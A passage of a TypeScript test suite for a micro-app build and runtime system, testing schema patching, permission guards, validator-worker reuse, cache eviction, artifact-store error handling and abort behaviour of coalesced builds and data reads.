          await fetch(fx.toString());
          await fetch('https://quotes.example.com/v1/status');
          await fetch('./manifest.json');
        };
        return <main><button type="button" onClick={() => void lookup('Miami', 25.77, -80.19)}>Lookup</button></main>;
      }`;
    const builtLegit = await store.build({ ...base, source: { tsx: legitTsx, css: '' } });
    assert.ok(builtLegit.versionId);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('prepareForwardCompatiblePatch strips deep-equal non-primitive and nested additive unknown fields under replace mode while keeping new typos', () => {
  const schema = {
    type: 'object',
    required: ['title'],
    additionalProperties: false,
    properties: {
      title: { type: 'string' },
      location: {
        type: 'object',
        additionalProperties: false,
        properties: {
          name: { type: 'string' },
        },
      },
    },
  };

  const prior = {
    title: 'Original',
    // Top-level non-primitive unknown fields added by a newer additive schema version
    futureMeta: { version: 2, flags: ['vip', 'synced'], nested: { score: 9 } },
    futureTags: [
      { id: 't1', label: 'alpha' },
      { id: 't2', label: 'beta' },
    ],
    // Known nested object containing nested unknown primitive + object/array fields
    location: {
      name: 'Hall A',
      futureVenueId: 'venue-42',
      futureCoords: { lat: 25.77, lng: -80.19, tags: ['indoor'] },
    },
  };

  // Simulate live codec snapshot where `existing` is structuredClone(prior) and app spreads `...record.data`
  const clonedPrior = structuredClone(prior);
  const userReplacement = {
    ...structuredClone(prior),
    title: 'Updated Title',
    location: {
      ...structuredClone(prior.location),
      name: 'Hall B',
    },
  };

  const prepared = prepareForwardCompatiblePatch(clonedPrior, userReplacement, schema, undefined, { mode: 'replace' });
  // toValidate must contain ONLY known fields at top-level and nested depths
  assert.deepEqual(prepared.toValidate, {
    title: 'Updated Title',
    location: { name: 'Hall B' },
  });
  // toWrite must preserve ALL untouched additive unknown fields at every depth
  assert.deepEqual(prepared.toWrite, {
    title: 'Updated Title',
    futureMeta: { version: 2, flags: ['vip', 'synced'], nested: { score: 9 } },
    futureTags: [
      { id: 't1', label: 'alpha' },
      { id: 't2', label: 'beta' },
    ],
    location: {
      name: 'Hall B',
      futureVenueId: 'venue-42',
      futureCoords: { lat: 25.77, lng: -80.19, tags: ['indoor'] },
    },
  });

  // Brand-new hallucinated unknown fields (top-level or nested) or mutated unknown fields stay in toValidate for Ajv to reject
  const mutatedReplacement = {
    ...structuredClone(prior),
    brandNewTypo: 'nope',
    futureMeta: { version: 999, flags: ['changed'], nested: { score: 0 } },
    location: {
      ...structuredClone(prior.location),
      hallucinatedNested: true,
    },
  };
  const rejected = prepareForwardCompatiblePatch(clonedPrior, mutatedReplacement, schema, undefined, {
    mode: 'replace',
  });
  assert.equal(rejected.toValidate.brandNewTypo, 'nope');
  assert.deepEqual(rejected.toValidate.futureMeta, { version: 999, flags: ['changed'], nested: { score: 0 } });
  assert.equal((rejected.toValidate.location as Record<string, unknown>).hallucinatedNested, true);
  // Untouched nested unknown fields from prior are still stripped
  assert.equal('futureVenueId' in (rejected.toValidate.location as Record<string, unknown>), false);
});

test('AppStore.module(uri) never exposes .native(), blocks unbound paths, and runtime-modules fails closed on missing write binding or schema', async () => {
  const bundle = WATCHLISTS_BUNDLE;
  const paths = protocolPaths(bundle);
  const boot = {
    manifest: {
      schemaVersion: 1 as const,
      appId: 'app-guard-module-test',
      name: 'Guard Test',
      description: 'Verifies guarded AppStore.module and fail-closed codec validation.',
      runtimeVersion: 1,
      bindings: [
        {
          module: WATCHLISTS_URI,
          fingerprint: 'fp',
          paths: ['watchlist'],
          permissions: ['read' as const],
        },
      ],
      dataSources: [],
    },
    modules: [
      {
        id: bundle.id,
        label: bundle.label,
        definition: bundle.definition,
        schemas: bundle.schemas,
        paths,
      },
    ],
    fixtures: {},
    demo: false,
    demoSplash: false,
  };

  // 1. Live AppStore.module(uri): no .native(), blocks unbound module/path, enforces permissions on .collection().
  const typedModules = buildTypedModulesMap(boot, () => undefined);
  const storeDef = buildAppStoreDefinition(boot, typedModules);
  const factorySym = Object.getOwnPropertySymbols(storeDef).find(s => s.description === 'storeFactory');
  assert.ok(factorySym, 'defineStore must expose internal storeFactory symbol');
  const ac = new AbortController();
  const liveStore = (storeDef as any)[factorySym](
    {
      signal: ac.signal,
      getEnbox: () => undefined,
      subscribeConnection: () => () => {},
      onClose: () => () => {},
    },
    {},
  );

  const guardedLiveMod = liveStore.module(WATCHLISTS_URI);
  assert.equal('native' in guardedLiveMod, false, 'live app.module(uri) must NEVER expose .native');
  assert.equal((guardedLiveMod as any).native, undefined);
  assert.throws(() => liveStore.module('https://enbox.id/modules/notes/v1'), /has not requested that data permission/);
  assert.throws(() => guardedLiveMod.collection('watchlist/stock'), /has not requested that data permission/);
  const guardedLiveCol = guardedLiveMod.collection('watchlist');
  await assert.rejects(() => guardedLiveCol.create.run({ name: 'Should fail' }), /not requested write permission/);
  await assert.rejects(() => guardedLiveCol.delete.run('id-1'), /not requested delete permission/);
  ac.abort();

  // 2. Demo AppStore.module(uri): parity with live mode (no .native(), blocks unbound paths).
  const demoApp = createDemoApplication({ ...boot, demo: true });
  const demoStore = demoApp.store(RuntimeAppStore);
  const guardedDemoMod = demoStore.module(WATCHLISTS_URI);
  assert.equal('native' in guardedDemoMod, false, 'demo app.module(uri) must NEVER expose .native');
  assert.throws(() => guardedDemoMod.collection('watchlist/stock'), /has not requested that data permission/);
  await demoApp.dispose();

  // 3. runtime-modules codec encode() fails closed when path lacks write binding or schema.
  const typedWatchlistMod = typedModules.get(WATCHLISTS_URI) as any;
  const watchlistCodec = typedWatchlistMod.codecs.watchlist;
  assert.ok(watchlistCodec && typeof watchlistCodec.encode === 'function');
  await assert.rejects(
    () => watchlistCodec.encode({ name: 'Tech' }, { modulePath: 'watchlist' }),
    /not requested write permission/,
    'codec.encode must fail closed when binding is read-only (!hasSchemaBinding)',
  );

  // Even if write permission exists, missing schema in bundle.schemas must fail closed!
  const missingSchemaBoot = {
    ...boot,
    manifest: {
      ...boot.manifest,
      bindings: [
        {
          module: WATCHLISTS_URI,
          fingerprint: 'fp',
          paths: ['watchlist'],
          permissions: ['read' as const, 'write' as const],
        },
      ],
    },
    modules: [{ ...boot.modules[0]!, schemas: {} }],
  };
  const missingSchemaTyped = buildTypedModulesMap(missingSchemaBoot, () => undefined).get(WATCHLISTS_URI) as any;
  await assert.rejects(
    () => missingSchemaTyped.codecs.watchlist.encode({ name: 'Tech' }, { modulePath: 'watchlist' }),
    /schema is unavailable/,
    'codec.encode must fail closed when schema is missing',
  );

  // 4. build.mjs rejects app.module(uri).native() at compile time too.
  const dir = await mkdtemp(join(tmpdir(), 'briand-module-native-build-'));
  try {
    const store = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts'),
      sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'sandbox'), useBwrap: false }),
      capturePreviews: false,
    });
    const pkg = sampleAppPackage();
    pkg.source.tsx = `import React from 'react';
      import { useFeature } from '@enbox/react';
      import { AppStore } from './runtime';
      export default function App() {
        const app = useFeature(AppStore);
        const raw = (app.module('${WATCHLISTS_URI}') as any).native;
        const typedCheck = app.module('${WATCHLISTS_URI}').native();
        return <main>{String(Boolean(raw))}{String(Boolean(typedCheck))}</main>;
      }`;
    await assert.rejects(() => store.build(pkg), /Property 'native' does not exist|APP_BUILD_INVALID/i);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('build.mjs collectSchemaKeys resolves #/$defs inside external $ref against the containing external schema', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-ext-defs-'));
  try {
    const store = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts'),
      sandbox: new WorkerSandboxManager({ lotsBaseDir: join(dir, 'sandbox'), useBwrap: false }),
      capturePreviews: false,
    });
    const modUri = 'https://example.org/modules/ext-defs/v1';
    const itemSchemaUri = `${modUri}/schemas/item`;
    const sharedSchemaUri = `${modUri}/schemas/shared`;
    const modBundle: ProtocolBundle = {
      id: 'ext-defs',
      label: 'External Defs',
      description: 'Test module with external ref containing local $defs.',
      source: 'imported',
      definition: {
        module: modUri,
        published: true,
        types: { item: { schema: itemSchemaUri, dataFormats: ['application/json'] } },
        structure: { item: {} },
      },
      schemas: {
        [sharedSchemaUri]: {
          $schema: 'https://json-schema.org/draft/2020-12/schema',
          $id: sharedSchemaUri,
          type: 'object',
          $defs: {
            namedPayload: {
              type: 'object',
              properties: { externalTitle: { type: 'string' } },
            },
          },
          allOf: [{ $ref: '#/$defs/namedPayload' }],
        },
        [itemSchemaUri]: {
          $schema: 'https://json-schema.org/draft/2020-12/schema',
          $id: itemSchemaUri,
          type: 'object',
          allOf: [{ $ref: sharedSchemaUri }],
          properties: { externalTitle: { type: 'string' }, idTag: { type: 'string' } },
          additionalProperties: false,
        },
      },
    };
    const pkg: AppBuildPackage = {
      manifest: {
        schemaVersion: 1,
        appId: 'app-ext-defs-check',
        name: 'External Defs Check',
        description: 'Verify external schema local $defs resolution.',
        runtimeVersion: 1,
        bindings: [{ module: modUri, fingerprint: 'fp', paths: ['item'], permissions: ['read', 'write'] }],
        dataSources: [],
      },
      modules: [{ ...modBundle, paths: protocolPaths(modBundle) }],
      source: {
        tsx: `import React from 'react';
          import { useFeature, useStore } from '@enbox/react';
          import { AppStore } from './runtime';
          export default function App() {
            const app = useFeature(AppStore);
            const col = app.collection('${modUri}', 'item');
            const { records } = useStore(col);
            return (
              <main>
                <button type="button" onClick={() => void col.create.run({ externalTitle: 'ok' })}>Add</button>
                <span>{records.length}</span>
              </main>
            );
          }`,
        css: 'main { padding: 8px; }',
      },
    };
    const artifact = await store.build(pkg);
    assert.equal(artifact.files.length, 11);

    // Unknown field must still be rejected by strictSchemaKeys.
    const invalidPkg: AppBuildPackage = {
      ...pkg,
      source: {
        ...pkg.source,
        tsx: pkg.source.tsx.replace("{ externalTitle: 'ok' }", "{ bogusUnknownField: 'bad' }"),
      },
    };
    await assert.rejects(() => store.build(invalidPkg), /bogusUnknownField|APP_BUILD_INVALID/i);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('runtime-modules reuses a lazy singleton validator Worker, resets on error, and bounds/clears decodedSnapshots', async () => {
  const prevWorker = (globalThis as any).Worker;
  const prevUrl = (globalThis as any).__BRIAND_VALIDATOR_URL__;
  let spawned = 0;
  let terminated = 0;
  let failNext = false;

  class FakeWorker {
    onmessage: ((ev: { data: any }) => void) | null = null;
    onerror: (() => void) | null = null;
    constructor(_url: string) {
      spawned += 1;
    }
    postMessage(_msg: any) {
      queueMicrotask(() => {
        if (failNext) {
          failNext = false;
          this.onerror?.();
          return;
        }
        this.onmessage?.({ data: { valid: true } });
      });
    }
    terminate() {
      terminated += 1;
    }
  }

  (globalThis as any).Worker = FakeWorker;
  (globalThis as any).__BRIAND_VALIDATOR_URL__ = 'https://example.test/validator.js';
  disposeValidatorWorker();
  try {
    // Multiple sequential and concurrent writes reuse a single lazily spawned Worker.
    await validateRecordWithWorker('https://example.test/m', 'item', { a: 1 });
    await Promise.all([
      validateRecordWithWorker('https://example.test/m', 'item', { a: 2 }),
      validateRecordWithWorker('https://example.test/m', 'item', { a: 3 }),
    ]);
    assert.equal(spawned, 1, 'validator Worker must be spawned once lazily and reused');
    assert.equal(terminated, 0);

    // Worker error terminates and recreates lazily on next write.
    failNext = true;
    await assert.rejects(
      () => validateRecordWithWorker('https://example.test/m', 'item', { a: 4 }),
      /validation failed/i,
    );
    assert.equal(terminated, 1);
    await validateRecordWithWorker('https://example.test/m', 'item', { a: 5 });
    assert.equal(spawned, 2);

    // LRU cap at 2,000 + clearDecodedSnapshots() on dispose.
    const modUri = 'https://example.test/modules/lru/v1';
    const schemaUri = `${modUri}/schemas/item`;
    const boot = {
      manifest: {
        schemaVersion: 1 as const,
        appId: 'app-lru-test',
        name: 'LRU Test',
        description: 'LRU snapshot cap test',
        runtimeVersion: 1,
        bindings: [
          { module: modUri, fingerprint: 'fp', paths: ['item'], permissions: ['read' as const, 'write' as const] },
        ],
        dataSources: [],
      },
      modules: [
        {
          id: 'lru',
          label: 'LRU',
          definition: {
            module: modUri,
            published: true,
            types: { item: { schema: schemaUri, dataFormats: ['application/json'] } },
            structure: { item: {} },
          },
          schemas: {
            [schemaUri]: { type: 'object', properties: { title: { type: 'string' } }, additionalProperties: false },
          },
          paths: [{ path: 'item', schemaUri, immutable: false, encrypted: false }],
        },
      ],
      fixtures: {},
      demo: false,
      demoSplash: false,
    };
    const typed = buildTypedModulesMap(boot, () => undefined).get(modUri) as any;
    const codec = typed.codecs.item;
    for (let i = 0; i < 2005; i++) {
      await codec.decode(
        { json: async () => ({ title: `item-${i}`, futureAdditiveField: `keep-${i}` }) },
        'application/json',
        { modulePath: 'item', recordId: `rec-${i}` },
      );
    }
    // Oldest entry (rec-0) was evicted by 2,000 LRU cap; newest (rec-2004) still preserves futureAdditiveField.
    const encodedOld = await codec.encode({ title: 'updated-0' }, { modulePath: 'item', recordId: 'rec-0' });
    const parsedOld = JSON.parse(await encodedOld.data.text());
    assert.equal(parsedOld.futureAdditiveField, undefined, 'LRU eviction must drop entries beyond 2,000');

    const encodedNew = await codec.encode({ title: 'updated-2004' }, { modulePath: 'item', recordId: 'rec-2004' });
    const parsedNew = JSON.parse(await encodedNew.data.text());
    assert.equal(parsedNew.futureAdditiveField, 'keep-2004', 'recent entry stays cached within LRU bound');

    clearDecodedSnapshots();
    const encodedAfterClear = await codec.encode(
      { title: 'updated-2004-b' },
      { modulePath: 'item', recordId: 'rec-2004' },
    );
    const parsedAfterClear = JSON.parse(await encodedAfterClear.data.text());
    assert.equal(parsedAfterClear.futureAdditiveField, undefined, 'clearDecodedSnapshots must empty the cache');
  } finally {
    disposeValidatorWorker();
    assert.equal(terminated, 2, 'disposeValidatorWorker must terminate active worker');
    (globalThis as any).Worker = prevWorker;
    if (prevUrl === undefined) delete (globalThis as any).__BRIAND_VALIDATOR_URL__;
    else (globalThis as any).__BRIAND_VALIDATOR_URL__ = prevUrl;
  }
});

test('createSingletonCollection wires live subscribe updates, checks parent existence on create, and enforces within on patch', async () => {
  const modUri = 'https://example.test/modules/singleton/v1';
  let subListener: ((event?: any) => void) | undefined;
  let subClosed = false;
  let queryValues = [{ record: { id: 's1', contextId: 'p1/s1' }, value: { label: 'Initial' } }];
  let parentReadStatus = 200;
  let parentReadContextId = 'p1';
  const patchCalls: Array<{ path: string; id: string; patch: any }> = [];
  const setCalls: Array<{ path: string; req: any }> = [];
  const closeCallbacks: Array<() => void> = [];

  const fakeContext = {
    onClose: (fn: () => void) => closeCallbacks.push(fn),
    enbox: () => ({
      dwn: {
        records: {
          read: async () => ({
            status: { code: parentReadStatus },
            record:
              parentReadStatus === 200
                ? { contextId: parentReadContextId, module: modUri, modulePath: 'parent' }
                : undefined,
          }),
        },
      },
    }),
    command: <I, O>(fn: (input: I) => Promise<O>) => ({
      getSnapshot: () => ({ pendingCount: 0, pendingInputs: [], error: undefined }),
      subscribe: () => () => {},
      reset: () => {},
      isCurrent: () => true,
      run: fn,
    }),
  };

  const fakeModuleStore = {
    native: () => ({
      records: {
        query: async () => ({ records: queryValues }),
        subscribe: async (_path: string, _opts: any, listener: (event?: any) => void) => {
          subListener = listener;
          return {
            close: async () => {
              subClosed = true;
            },
          };
        },
        set: async (path: string, req: any) => {
          setCalls.push({ path, req });
          return { id: 's1', contextId: 'p1/s1' };
        },
        read: async (_path: string, id: string) => ({
          id,
          contextId: id === 'other-rec' ? 'p2/other-rec' : 'p1/s1',
        }),
        patch: async (path: string, id: string, patch: any) => {
          patchCalls.push({ path, id, patch });
          return { id, contextId: 'p1/s1' };
        },
        delete: async () => {},
      },
    }),
  } as any;

  const col = createSingletonCollection(
    fakeContext,
    fakeModuleStore,
    { module: modUri, fingerprint: 'fp', paths: ['parent/singleton'], permissions: ['read', 'write', 'delete'] },
    'parent/singleton',
    { path: 'parent/singleton', parentPath: 'parent', immutable: false, encrypted: false },
    'p1',
  );

  // 1. Live DWN sync subscription reloads singleton collection on matching within event.
  const snapshots: any[] = [];
  const unsub = col.subscribe(snap => snapshots.push(snap));
  await new Promise(resolve => setTimeout(resolve, 10));
  assert.ok(subListener, 'subscribe must wire typed.records.subscribe via onStart');
  assert.equal((col.getSnapshot().records[0]?.value as any)?.label, 'Initial');

  queryValues = [{ record: { id: 's1', contextId: 'p1/s1' }, value: { label: 'Synced' } }];
  // Event for a different parent is ignored.
  subListener!({ record: { contextId: 'p2/other' } });
  await new Promise(resolve => setTimeout(resolve, 10));
  assert.equal((col.getSnapshot().records[0]?.value as any)?.label, 'Initial');
  // Event for matching parent triggers silent reload.
  subListener!({ record: { contextId: 'p1/s1' } });
  await new Promise(resolve => setTimeout(resolve, 10));
  assert.equal((col.getSnapshot().records[0]?.value as any)?.label, 'Synced');

  // 2. patch rejects record ID belonging to a different parent context before calling typed.records.patch.
  await assert.rejects(
    () => col.patch.run({ id: 'other-rec', patch: { label: 'Tamper' } }),
    /belongs to another parent context/,
  );
  assert.equal(patchCalls.length, 0);
  await col.patch.run({ id: 's1', patch: { label: 'Allowed' } });
  assert.equal(patchCalls.length, 1);

  // 3. create mirrors parent-existence check.
  parentReadStatus = 404;
  await assert.rejects(() => col.create.run({ label: 'Orphan' }), /parent record is unavailable/i);
  assert.equal(setCalls.length, 0);
  parentReadStatus = 200;
  parentReadContextId = 'p1';
  await col.create.run({ label: 'Valid' });
  assert.equal(setCalls.length, 1);

  unsub();
  await new Promise(resolve => setTimeout(resolve, 5));
  assert.equal(subClosed, true, 'unsubscribing last listener must close DWN subscription');
});

test('createObservedCollection attaches watch lazily and childrenCache evicts entries when listener count drops to 0', async () => {
  // 1. Lazy watch in createObservedCollection: never attaches until first subscribe(), detaches at 0 listeners.
  let watchAttachCount = 0;
  let watchDetachCount = 0;
  let idleCount = 0;
  let version = 1;
  const obs = createObservedCollection<{ v: number }>({
    getVersion: () => version,
    computeSnapshot: () => ({
      status: 'ready',
      records: [{ v: version }],
      hasMore: false,
      current: true,
      isLoadingMore: false,
    }),
    watch: () => {
      watchAttachCount += 1;
      return () => {
        watchDetachCount += 1;
      };
    },
    onIdle: () => {
      idleCount += 1;
    },
  });
  assert.equal(watchAttachCount, 0, 'watch must not attach eagerly before subscribe()');
  // Unsubscribed getSnapshot still observes version bumps cleanly without leaking listeners.
  version = 2;
  const snap2 = obs.getSnapshot();
  assert.equal(snap2.status, 'ready');
  assert.equal(snap2.records?.[0]?.v, 2);
  assert.equal(watchAttachCount, 0);
  const unsub1 = obs.subscribe(() => {});
  const unsub2 = obs.subscribe(() => {});
  assert.equal(watchAttachCount, 1);
  unsub1();
  assert.equal(watchDetachCount, 0);
  assert.equal(idleCount, 0);
  unsub2();
  assert.equal(watchDetachCount, 1);
  assert.equal(idleCount, 1);

  // 2. Demo childrenCache evicts entry when last listener unsubscribes.
  const watchlists = findModule('stock-watchlists')!.bundle;
  const modUri = watchlists.definition.module;
  const demoApp = createDemoApplication({
    manifest: {
      schemaVersion: 1,
      appId: 'app-children-evict',
      name: 'Children Evict',
      description: 'Verify childrenCache eviction.',
      runtimeVersion: 1,
      bindings: [{ module: modUri, fingerprint: 'fp', paths: ['watchlist', 'watchlist/stock'], permissions: ['read'] }],
      dataSources: [],
    },
    modules: [
      {
        id: watchlists.id,
        label: watchlists.label,
        definition: watchlists.definition,
        schemas: watchlists.schemas,
        paths: protocolPaths(watchlists).map(({ schema: _s, ...p }) => p),
      },
    ],
    fixtures: {},
    demo: true,
    demoSplash: false,
  });
  try {
    const store = demoApp.store(RuntimeAppStore);
    const c1 = store.children(modUri, 'watchlist/stock', ['ctx-a']);
    const c1Same = store.children(modUri, 'watchlist/stock', ['ctx-a']);
    assert.equal(c1, c1Same, 'active children entry is cached while in use');
    const unsubDemo = c1.subscribe(() => {});
    unsubDemo();
    const c2AfterIdle = store.children(modUri, 'watchlist/stock', ['ctx-a']);
    assert.notEqual(c2AfterIdle, c1, 'childrenCache must evict entry when listener count drops to 0');
  } finally {
    await demoApp.dispose();
  }
});

test('MicroAppArtifactStore cleans buildRoot on setup errors, throws APP_ARTIFACT_CORRUPT on non-string file.data, and isolates coalesced caller aborts', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-artifact-p2-'));
  try {
    const sandbox = new WorkerSandboxManager({ lotsBaseDir: join(dir, 'sandbox'), useBwrap: false });

    // 1. Setup error inside buildOnce (after mkdir(workDir/src), before runLotCommand) still cleans up buildRoot in finally!
    const tempTemplateDir = join(dir, 'temp-template');
    await cp(MICROAPP_TEMPLATE_DIR, tempTemplateDir, { recursive: true });
    const brokenTemplateRoot = join(dir, 'artifacts-setup-fail');
    const brokenStore = new MicroAppArtifactStore({
      rootDir: brokenTemplateRoot,
      sandbox,
      templateDir: tempTemplateDir,
      capturePreviews: false,
    });
    const pkg = sampleAppPackage();
    // Warm this.fingerprint on first valid build, then break a template file so buildSourceFiles throws mid-setup on the next build.
    await brokenStore.build(pkg);
    await rm(join(tempTemplateDir, 'serve.mjs'));
    const pkgSetupFail: AppBuildPackage = {
      ...pkg,
      manifest: { ...pkg.manifest, appId: 'app-setup-fail-clean' },
    };
    await assert.rejects(() => brokenStore.build(pkgSetupFail));
    const appDir = join(brokenTemplateRoot, pkgSetupFail.manifest.appId);
    const versions = await readdir(appDir);
    assert.equal(versions.length, 1);
    const leftover = (await readdir(join(appDir, versions[0]!))).filter(name => name.startsWith('build-'));
    assert.deepEqual(leftover, [], 'buildRoot must be removed even when setup fails before runLotCommand');

    // 2. Malformed non-string file.data in stored artifact.json throws MicroAppBuildError(APP_ARTIFACT_CORRUPT).
    const readRoot = join(dir, 'artifacts-corrupt');
    const store = new MicroAppArtifactStore({ rootDir: readRoot, sandbox, capturePreviews: false });
    const built = await store.build(pkg);
    const corruptStored = {
      ...built,
      files: built.files.map((f, idx) => (idx === 0 ? { ...f, data: 12345 } : f)),
    };
    await writeFile(join(readRoot, built.appId, built.versionId, 'artifact.json'), JSON.stringify(corruptStored));
    await assert.rejects(
      () => store.read(built.appId, built.versionId),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_ARTIFACT_CORRUPT',
    );

    // 3. Remote builder response with non-string file.data throws MicroAppBuildError(APP_ARTIFACT_CORRUPT).
    const remoteCorruptStore = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts-remote-corrupt'),
      sandbox,
      remoteBuilderUrl: 'http://builder.invalid/build',
      remoteBuilderFetch: async () =>
        new Response(JSON.stringify({ ok: true, artifact: corruptStored }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        }),
    });
    await assert.rejects(
      () => remoteCorruptStore.build(pkg),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_ARTIFACT_CORRUPT',
    );

    // 4. Coalesced build(): caller 1 aborting does NOT cancel caller 2; both aborting cancels shared fetch!
    let fetchCalls = 0;
    let sharedAborted = false;
    let releaseFetch!: () => void;
    const remoteVerifiedArtifact = {
      ...built,
      verification: {
        status: 'verified',
        structuralPassed: true,
        requiredViews: [
          { id: 'desktop-overview', completed: true },
          { id: 'mobile-overview', completed: true },
        ],
        requestedCheckIds: [],
        executedCheckIds: [],
        passedCheckIds: [],
        failedChecks: [],
        timedOut: false,
      },
    };
    const coalescedStore = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts-coalesce'),
      sandbox,
      remoteBuilderUrl: 'http://builder.invalid/build',
      remoteBuilderFetch: async (_url, init) => {
        fetchCalls += 1;
        await new Promise<void>((resolve, reject) => {
          releaseFetch = resolve;
          init?.signal?.addEventListener(
            'abort',
            () => {
              sharedAborted = true;
              reject(init.signal?.reason ?? new Error('aborted'));
            },
            { once: true },
          );
        });
        return new Response(JSON.stringify({ ok: true, artifact: remoteVerifiedArtifact }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        });
      },
    });
    const ac1 = new AbortController();
    const ac2 = new AbortController();
    const p1 = coalescedStore.build(pkg, { signal: ac1.signal });
    const p2 = coalescedStore.build(pkg, { signal: ac2.signal });
    await new Promise(resolve => setTimeout(resolve, 15));
    assert.equal(fetchCalls, 1, 'concurrent identical builds must coalesce');
    ac1.abort(new Error('caller-1-cancelled'));
    await assert.rejects(() => p1, /caller-1-cancelled/);
    assert.equal(sharedAborted, false, 'aborting caller 1 must NOT abort shared build for caller 2');
    releaseFetch();
    const res2 = await p2;
    assert.equal(res2.versionId, built.versionId);

    // When ALL callers abort, the shared build signal aborts.
    const pkg2: AppBuildPackage = { ...pkg, manifest: { ...pkg.manifest, appId: 'app-coalesce-all-abort' } };
    const ac3 = new AbortController();
    const ac4 = new AbortController();
    const p3 = coalescedStore.build(pkg2, { signal: ac3.signal });
    const p4 = coalescedStore.build(pkg2, { signal: ac4.signal });
    await new Promise(resolve => setTimeout(resolve, 15));
    ac3.abort(new Error('c3'));
    await assert.rejects(() => p3, /c3/);
    assert.equal(sharedAborted, false);
    ac4.abort(new Error('c4'));
    await assert.rejects(() => p4, /c4/);
    assert.equal(sharedAborted, true, 'aborting all callers must cancel the shared build');
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('AppDataSources coalesced read does not let caller 1 abort cancel caller 2, and aborts shared fetch when all callers abort', async () => {
  let transportCalls = 0;
  let sharedSignalAborted = false;
  let releaseTransport!: () => void;
  const service = new AppDataSources({
    secret: 'test-coalesced-abort-secret-minimum-32-bytes',
    dnsLookup: async () => [{ address: '93.184.216.34', family: 4 }],
    transport: async (url, signal) => {
      transportCalls += 1;
      await new Promise<void>((resolve, reject) => {
        releaseTransport = resolve;
        signal?.addEventListener(
          'abort',
          () => {
            sharedSignalAborted = true;
            reject(new Error('transport-aborted'));
          },
          { once: true },
        );
      });
      return { body: JSON.stringify({ ok: url.pathname }), contentType: 'application/json' };
    },
  });

  const src = { id: 'rates', label: 'Rates', url: 'https://api.example.com/rates', format: 'json' as const };
  const ac1 = new AbortController();
  const ac2 = new AbortController();
  const r1 = service.read(src, {}, ac1.signal);
  const r2 = service.read(src, {}, ac2.signal);
  await new Promise(resolve => setTimeout(resolve, 15));
  assert.equal(transportCalls, 1);

  ac1.abort();
  await assert.rejects(() => r1, /cancelled/);
  assert.equal(sharedSignalAborted, false, 'caller 1 abort must not cancel shared fetch for caller 2');
  releaseTransport();
  const out2 = await r2;
  assert.deepEqual(out2.data, { ok: '/rates' });

  // All callers abort -> shared transport signal aborts.
  const src2 = { id: 'rates2', label: 'Rates2', url: 'https://api.example.com/rates2', format: 'json' as const };
  const ac3 = new AbortController();
  const ac4 = new AbortController();
  const r3 = service.read(src2, {}, ac3.signal);
  const r4 = service.read(src2, {}, ac4.signal);
  await new Promise(resolve => setTimeout(resolve, 15));
  ac3.abort();
  await assert.rejects(() => r3, /cancelled/);
  assert.equal(sharedSignalAborted, false);
  ac4.abort();
  await assert.rejects(() => r4, /cancelled/);
  assert.equal(sharedSignalAborted, true, 'aborting all callers must abort shared transport');
});
